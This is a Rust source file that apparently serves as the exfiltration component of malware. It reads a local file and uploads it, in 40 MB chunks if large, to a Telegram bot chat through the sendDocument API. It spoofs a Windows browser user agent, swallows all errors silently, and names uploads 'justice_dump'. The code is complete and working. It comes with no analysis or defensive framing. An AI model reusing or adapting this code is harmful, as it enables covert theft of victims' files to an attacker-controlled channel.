use std::fs;
use std::path::Path;

pub fn send_file(bot_token: &str, chat_id: &str, file_path: &str) {
    let p = Path::new(file_path);
    if !p.exists() {
        return;
    }

    let file_size = fs::metadata(p).map(|m| m.len()).unwrap_or(0);

    if file_size > 50 * 1024 * 1024 {
        // Telegram лимит 50 МБ — разбиваем на части
        send_chunked(bot_token, chat_id, p);
        return;
    }

    let client = match reqwest::blocking::Client::builder()
        .user_agent("Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
        .timeout(std::time::Duration::from_secs(60))
        .build()
    {
        Ok(c) => c,
        Err(_) => return,
    };

    let url = format!("https://api.telegram.org/bot{}/sendDocument", bot_token);

    let file_bytes = match fs::read(p) {
        Ok(b) => b,
        Err(_) => return,
    };

    let part = match reqwest::blocking::multipart::Part::bytes(file_bytes)
        .file_name("justice_dump.bin")
        .mime_str("application/octet-stream")
    {
        Ok(p) => p,
        Err(_) => return,
    };

    let form = reqwest::blocking::multipart::Form::new()
        .text("chat_id", chat_id.to_string())
        .part("document", part);

    let _ = client.post(&url).multipart(form).send();
}

fn send_chunked(bot_token: &str, chat_id: &str, file: &Path) {
    let data = match fs::read(file) {
        Ok(d) => d,
        Err(_) => return,
    };

    let chunk_size = 40 * 1024 * 1024;
    let total_chunks = (data.len() + chunk_size - 1) / chunk_size;

    let client = match reqwest::blocking::Client::builder()
        .user_agent("Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
        .timeout(std::time::Duration::from_secs(120))
        .build()
    {
        Ok(c) => c,
        Err(_) => return,
    };

    let url = format!("https://api.telegram.org/bot{}/sendDocument", bot_token);

    for (i, chunk) in data.chunks(chunk_size).enumerate() {
        let part = match reqwest::blocking::multipart::Part::bytes(chunk.to_vec())
            .file_name(format!("justice_dump_part_{}_of_{}.bin", i + 1, total_chunks))
            .mime_str("application/octet-stream")
        {
            Ok(p) => p,
            Err(_) => continue,
        };

        let form = reqwest::blocking::multipart::Form::new()
            .text("chat_id", chat_id.to_string())
            .part("document", part);

        let _ = client.post(&url).multipart(form).send();
        std::thread::sleep(std::time::Duration::from_millis(500));
    }
}